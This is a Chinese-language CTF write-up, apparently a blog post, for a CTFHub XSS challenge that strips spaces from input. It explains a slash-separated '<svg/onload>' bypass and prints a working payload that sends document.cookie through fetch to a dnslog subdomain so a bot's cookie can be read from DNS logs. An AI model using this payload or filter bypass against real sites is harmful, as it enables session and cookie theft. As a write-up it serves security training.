---
layout: post
title: CTFHub XSS过滤空格Writeup
date: "2026-12-02 13:20:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, xss, web]
---

## 一、学习环境

- 靶机：CTFHub技能树XSS过滤空格
- 地址：http://challenge-cec6c19ae3f8df00.sandbox.ctfhub.com:10800
- 外带通道：dnslog.cn
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，XSS
- 考点：空格过滤绕过、svg标签、DNS外带

## 三、解题思路

页面把name参数回显在h1里，但只要payload里出现空格，服务端就把它删掉。

普通payload靠空格分隔标签和属性，空格没了就散架。解决办法是用斜杠分隔，比如svg的onload写成`<svg/onload=...>`，斜杠在HTML解析里也能断开标签名和属性。

第二个坑是JS里的空格也会被删，`new Image()`会被削成`newImage()`，所以JS部分要用不带空格的写法，比如fetch加字符串拼接。

## 四、解题步骤

1、确认过滤行为。提交：

```
<img src=x onerror=alert(1)>
```

回显变成`<imgsrc=xonerror=alert(1)>`，空格全没了，标签失效。

2、换斜杠分隔，验证事件能执行：

```
<svg/onload=alert(1)>
```

3、构造无空格的取cookie脚本，用fetch发DNS请求：

```
<svg/onload=fetch(`http://`+document.cookie.replace(/[^a-zA-Z0-9]/g,``)+`.你的dnslog域名/`)>
```

4、把带payload的完整URL提交到/submit，等bot访问。

5、刷新dnslog，记录里的子域名去掉非字母数字后就是flag。

6、提交flag，平台返回正确。

## 五、踩坑记录

**坑一：空格被删导致标签失效**

现象：img标签提交后变成一堆连在一起的字符。

原因：过滤把空格全部删除，标签名和属性粘在一起，浏览器无法解析。

解决：用斜杠做分隔符，svg和img都支持这种写法。

**坑二：JS里也不能有空格**

现象：写了`new Image()`，回显变成`newImage()`，脚本报错。

原因：过滤是全局的，不分HTML还是JS。

解决：选不需要空格的写法，比如fetch加字符串拼接，或者用注释`/**/`当空隔。

**坑三：DNS没有记录**

现象：payload提交了，dnslog一直是空。

原因：cookie里有花括号和分号，直接拼进域名不合法，请求发不出去。

解决：用replace把非字母数字清掉。

## 六、问题与解答

**问：为什么用svg不用img。**

答：img的onerror本身就是关键字，很多题会被拦；svg的onload不常见，存活率高。

**问：斜杠为什么能代替空格。**

答：HTML解析器把斜杠当作自闭合标记，标签名和属性之间只要有一个分隔字符就能正确分词，斜杠满足条件。

**问：为什么外带要用DNS。**

答：DNS只依赖解析，不受出网策略影响，比HTTP回调稳定，也方便读取记录。

## 七、总结

1、先弄清过滤了什么字符，再动手写payload。
2、空格被过滤时，斜杠、注释、制表符都是替代品。
3、JS里的空格同样会被删，写payload时要整体考虑。
4、拿到bot的cookie只是第一步，还要有可靠的外带通道。
